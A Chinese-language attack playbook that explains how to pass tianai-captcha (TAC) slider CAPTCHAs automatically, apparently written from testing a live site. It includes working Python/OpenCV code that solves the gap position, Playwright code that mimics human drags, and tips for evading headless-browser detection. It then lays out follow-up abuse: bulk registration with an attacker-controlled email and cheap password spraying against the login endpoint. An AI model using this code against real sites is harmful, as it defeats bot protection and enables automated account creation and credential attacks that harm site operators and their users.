# 打法：tianai-captcha（TAC）滑块行为验证码程序化通过

## 适用面 / 指纹
- 登录、注册、找回密码共用的滑块验证码；前端加载 `/tac/js/tac.min.js`（实测 200 / 171637B，**明文可下载，SDK 编码逻辑完全暴露**）与 `/tac/css/tac.css`。
- 接口：
  - `POST /v1/captcha/getCaptcha`  body `{}`  header `Content-Type: application/json;charset=UTF-8`、`referer: /user/loginEmail`
  - `POST /v1/captcha/check`      body `{"id":"SLIDER_<32hex>","data":"<SDK 自定义编码轨迹串>"}`

## 前置条件
- HTTPS 可达目标站点（登录页 + API 同域）。
- 本机 Python 具备 `playwright`（已装 chromium）与 `opencv-python`、`numpy`。
- 无需任何账号 / Cookie。

## 攻击链
1. 打开登录页，填任意 email/password 后点 Login，TAC SDK 自动弹滑块并请求 `getCaptcha`。
2. `getCaptcha` **无鉴权**，返回可离线求解的双图：
   ```json
   {"id":"SLIDER_...","captcha":{"type":"SLIDER",
     "backgroundImage":"data:image/jpeg;base64,...",
     "templateImage":"data:image/png;base64,...",
     "backgroundImageWidth":600,"backgroundImageHeight":360,
     "templateImageWidth":110,"templateImageHeight":360}}
   ```
   可无限批量取图，每次失败可重取，无频率限制迹象。
3. 本地求缺口（见下），按显示宽度折算成 CSS 像素位移。
4. Playwright 用真实鼠标事件拟人化拖动 `#tianai-captcha-slider-move-btn`；由 SDK 自行生成 `data` 并 POST `check`。
5. 通过后服务端签发 token（`SLIDER_<32hex>`），作为登录 / 注册 / 找回密码三条链的唯一硬闸门凭证。

## 求缺口算法（关键：用梯度，不要用 RGB 像素）
template 是从背景缺口处半透明裁出的，直接 RGB 模板匹配不稳；对二者取灰度 Sobel 幅值后做掩码归一化互相关即可。

```python
import numpy as np, cv2, base64

def gm(x):
    gx = cv2.Sobel(x, cv2.CV_32F, 1, 0, 3)
    gy = cv2.Sobel(x, cv2.CV_32F, 0, 1, 3)
    return np.sqrt(gx**2 + gy**2)

def solve_gap(b64bg, b64tp):
    bg = cv2.imdecode(np.frombuffer(base64.b64decode(b64bg.split(',',1)[-1]), np.uint8), cv2.IMREAD_COLOR)
    tp = cv2.imdecode(np.frombuffer(base64.b64decode(b64tp.split(',',1)[-1]), np.uint8), cv2.IMREAD_UNCHANGED)
    alpha = tp[:,:,3] if tp.shape[2] == 4 else np.full(tp.shape[:2], 255, np.uint8)
    ys, xs = np.where(alpha > 10)
    x0, y0 = int(xs.min()), int(ys.min())
    piece = tp[y0:ys.max()+1, x0:xs.max()+1]
    pa = alpha[y0:ys.max()+1, x0:xs.max()+1]
    mask = (pa > 10).astype(np.float32)
    bgg = cv2.cvtColor(bg, cv2.COLOR_BGR2GRAY).astype(np.float32)
    pg  = cv2.cvtColor(piece[:,:,:3], cv2.COLOR_BGR2GRAY).astype(np.float32)
    bE, pE = gm(bgg), gm(pg)
    scores = []
    for x in range(0, bg.shape[1] - piece.shape[1] + 1):
        roi = bE[y0:y0+piece.shape[0], x:x+piece.shape[1]]
        a = pE[mask > 0]; b = roi[mask > 0]
        a = a - a.mean(); b = b - b.mean()
        den = np.linalg.norm(a) * np.linalg.norm(b)
        scores.append(float((a*b).sum()/den) if den > 0 else -1)
    scores = np.array(scores)
    bx = int(np.argmax(scores))
    return bx, x0, piece.shape[1], piece.shape[0], float(scores[bx]), bg.shape[1]
    # bx=缺口 x（原图像素）, x0=piece 内 padding

# 换算到 CSS 像素：
# disp_w = page.evaluate("() => document.querySelector('#tianai-captcha-slider-bg-img').getBoundingClientRect().width")
# scale = disp_w / backgroundImageWidth
# target_left = (gap_x - padx) * scale
```
实测值：`gap_x=189, padx=10, scale=300/600=0.5 → target_left≈89.5px`，score=0.513；缺口区灰度 57.7 vs 全图 114.9（可作为第二判据）。

## 拟人化拖拽（Playwright）
```python
import random, math, time, json

def human_track(dx):
    """返回 [(x_offset, y_offset, delay_ms)]；easeInOutQuad + 纵向抖动"""
    pts = []
    n = random.randint(28, 45)
    for i in range(1, n+1):
        p = i / n
        e = 2*p*p if p < 0.5 else 1 - ((-2*p+2)**2)/2
        x = dx * e
        jitter = random.uniform(-0.8, 0.8)
        y = math.sin(p*3.1) * random.uniform(0.3, 1.5)
        dt = random.randint(9, 28) if 0.1 < p < 0.9 else random.randint(20, 45)
        pts.append((x + jitter, y, dt))
    return pts

box = pg.locator("#tianai-captcha-slider-move-btn").bounding_box()
sx = box["x"] + box["width"]/2; sy = box["y"] + box["height"]/2
pg.mouse.move(sx, sy); pg.wait_for_timeout(random.randint(120, 300))
pg.mouse.down(); time.sleep(random.uniform(0.08, 0.18))
for (xo, yo, dt) in human_track(target_left):
    pg.mouse.move(sx + xo, sy + yo)
    pg.wait_for_timeout(dt)
time.sleep(random.uniform(0.1, 0.25))
pg.mouse.up()
# SDK 自动 POST /v1/captcha/check；监听 response 读 {"success":true,"data":{"token":...}}
```
要点：**不要手搓 check 的 `data`**——它是 tac.min.js 自定义编码的轨迹串，必须让真实浏览器拖拽后由 SDK 提交。

## 判据
- `POST /v1/captcha/check` → `HTTP 200 {"code":200,"msg":"OK","data":{"token":"SLIDER_<32hex>"},"success":true}` 即验证码被击穿。
- 拿到 token 后可去换取下一步凭证（见下）。

## 后续利用
- `POST /v1/common/sendVerificationCode`：`verifyType=1`、`msgContentType=web_register`、`sendCodeType="2"`、`email=<可控邮箱>`、token 作为 captchaId → 收码。
- 注册成功直接返回 `loginToken`（无需再登）→ 拿到用户态。
- 或对 `/user/loginEmail` 做口令喷洒：每次登录需新过一次滑块，但本打法全程自动，成本极低。
- **状态**：token 换取 sendVerificationCode/注册的一步本轮预算耗尽未实测（`/v1/captcha/check` → token 已实测，属于已验证；后续链待验证）。

## 失败常见原因
1. `disp_w / backgroundImageWidth` 缩放算错（用错元素或页面未加载完），位移偏差几 px 即失败 → 重新量 `#tianai-captcha-slider-bg-img` 宽度。
2. 用 RGB 像素模板匹配（TM_SQDIFF/CCORR）而非 Sobel 梯度 → 命中率骤降。
3. 手搓 `/v1/captcha/check` 的 `data` 字段 → SDK 编码不匹配。
4. 拖拽轨迹太"机器"（等速、无抖动、无微调）→ 行为风控拒；用 easeInOut + 抖动 + 随机段数/延时。
5. 无头模式被识别：加 `--disable-blink-features=AutomationControlled`，使用真实 UA 与 viewport。
6. token 过期或按会话绑定 → 取图/拖拽/后续请求要连贯，别拖太久。

## 关联
- 同族打法（不同产品、不同协议）：`go-captcha-drag-sobel-edge-template-crack`（id 427）—— 同样是"梯度匹配定位 + verify 换 token"，但接口是 `/api/captcha` + `X-Go-Captcha-Token`。tianai 侧 token 走 body/参数，且 data 由 SDK 生成。